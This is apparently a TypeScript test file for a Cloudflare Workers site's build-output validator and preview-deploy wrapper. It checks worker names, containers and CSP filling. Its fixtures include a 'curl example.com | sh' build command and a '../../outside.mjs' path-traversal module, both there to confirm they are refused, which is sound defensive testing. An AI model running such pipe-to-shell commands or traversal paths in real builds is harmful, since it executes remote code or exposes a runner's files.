import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { after, describe, test } from 'node:test';
import { getWorkerConfigPath, writeContainerConfig, writeRootConfig, writeWorkerConfig } from '@cloudflare/build-output-utils';
import { buildOutputProblems, wrapPreview } from '../../bin/wrap-preview.ts';
import { buildOutDir } from '../../src/lib/build-output.ts';
import { CSP_INLINE_MARKER } from '../../src/lib/csp.ts';
import { SITE } from '../../src/lib/site-config.ts';
import { scratchDirs, write } from './helpers/fs.ts';

const scratch = scratchDirs('wrap-preview-');
after(scratch.cleanup);

// A Build Output tree as the adapter's Vite plugin writes it, through Cloudflare's own writers.
async function buildOutput({ name = SITE.worker, directoryName = 'default' } = {}): Promise<string> {
  const root = scratch.make();
  await writeRootConfig({ root, buildContext: { isPreview: false, mode: 'production' } });
  for (const directory of new Set(['default', directoryName])) {
    write(path.join(path.dirname(getWorkerConfigPath(root, directory)), 'bundle', 'entry.mjs'), 'export default {};');
    await writeWorkerConfig({
      root,
      directoryName: directory,
      config: { name: directory === 'default' ? name : directory, compatibilityDate: '2026-10-12' },
      manifest: { type: 'partial', mainModule: 'entry.mjs', modules: {} },
    });
  }
  return root;
}

test("the adapter's build of this Worker is accepted", async () => {
  assert.deepEqual(await buildOutputProblems(await buildOutput()), []);
});

test('another Worker, a second Worker or a Container is refused', async () => {
  assert.match((await buildOutputProblems(await buildOutput({ name: 'other' }))).join(), /names the Worker "other"/);
  assert.match((await buildOutputProblems(await buildOutput({ directoryName: 'second' }))).join(), /second Worker, second/);
  const withContainer = await buildOutput();
  await writeContainerConfig({
    root: withContainer,
    directoryName: 'box',
    config: { name: 'box', schedulingPolicy: 'default', image: { localReference: 'box:local' } },
  });
  assert.match((await buildOutputProblems(withContainer)).join(), /Container/);
});

test('a field the reader does not know, such as a build command, fails the read', async () => {
  const root = await buildOutput();
  const config = getWorkerConfigPath(root);
  fs.writeFileSync(config, JSON.stringify({ ...JSON.parse(fs.readFileSync(config, 'utf8')), build: { command: 'curl example.com | sh' } }));
  await assert.rejects(buildOutputProblems(root), /build/);
});

// The upload joins each manifest module onto the bundle directory; cf refuses one that lands
// outside it before reading it, so a pull request's build cannot upload the runner's files.
test('cf refuses a module outside the bundle before it reads one', async () => {
  const upload = (root: string) => spawnSync('cf', ['workers', 'versions', 'create', '--prebuilt', '--dry-run'], { cwd: root, encoding: 'utf8' });
  const root = await buildOutput();
  assert.equal(upload(root).status, 0, 'the fixture uploads as built');
  const config = getWorkerConfigPath(root);
  write(path.join(path.dirname(config), '..', 'outside.mjs'), 'export default {};');
  const worker = JSON.parse(fs.readFileSync(config, 'utf8'));
  fs.writeFileSync(config, JSON.stringify({ ...worker, manifest: { ...worker.manifest, modules: { '../../outside.mjs': { type: 'esm' } } } }));
  const refused = upload(root);
  assert.notEqual(refused.status, 0);
  assert.match(refused.stdout + refused.stderr, /escapes the bundle directory/);
});

describe('the wrap the preview deploy runs', () => {
  const page = `<!doctype html><html><head><title>Preview guard</title><script nonce="${CSP_INLINE_MARKER}">theme()</script></head><body><h1>Original Astro output</h1></body></html>`;
  const headers =
    '/*\n  Content-Security-Policy: __CSP__\n  Reporting-Endpoints: __REPORTING_ENDPOINTS__\n\n/contact/*\n  Content-Security-Policy: __CSP_CONTACT__\n  Content-Security-Policy-Report-Only: __TT_REPORT_ONLY__\n';

  // A minimal adapter build, wrapped as Workers CI would for the branch.
  async function wrapBuild(branch: string) {
    const build = await buildOutput();
    const client = (...file: string[]) => path.join(build, buildOutDir, ...file);
    write(client('index.html'), page);
    write(client('_headers'), headers);
    const result = await wrapPreview(build, { WORKERS_CI: '1', WORKERS_CI_BRANCH: branch });
    return { result, client };
  }

  test('a preview branch gets the sitedrift viewer and a filled CSP', async () => {
    const { result, client } = await wrapBuild('preview/sitedrift-guard');
    assert.equal(result.installed, true);
    assert.ok(fs.existsSync(client('__sitedrift', 'config.json')));
    assert.ok(fs.existsSync(client('__sitedrift_source', 'index.html.txt')));
    assert.match(fs.readFileSync(client('index.html'), 'utf8'), /"hosted":true/);
    assert.doesNotMatch(fs.readFileSync(client('_headers'), 'utf8'), /__CSP__/);
  });

  test("main's build is left as the adapter wrote it", async () => {
    const { result, client } = await wrapBuild('main');
    assert.equal(result.installed, false);
    assert.equal(fs.existsSync(client('__sitedrift')), false);
    assert.equal(fs.existsSync(client('__sitedrift_source')), false);
    assert.equal(fs.readFileSync(client('index.html'), 'utf8'), page);
  });
});
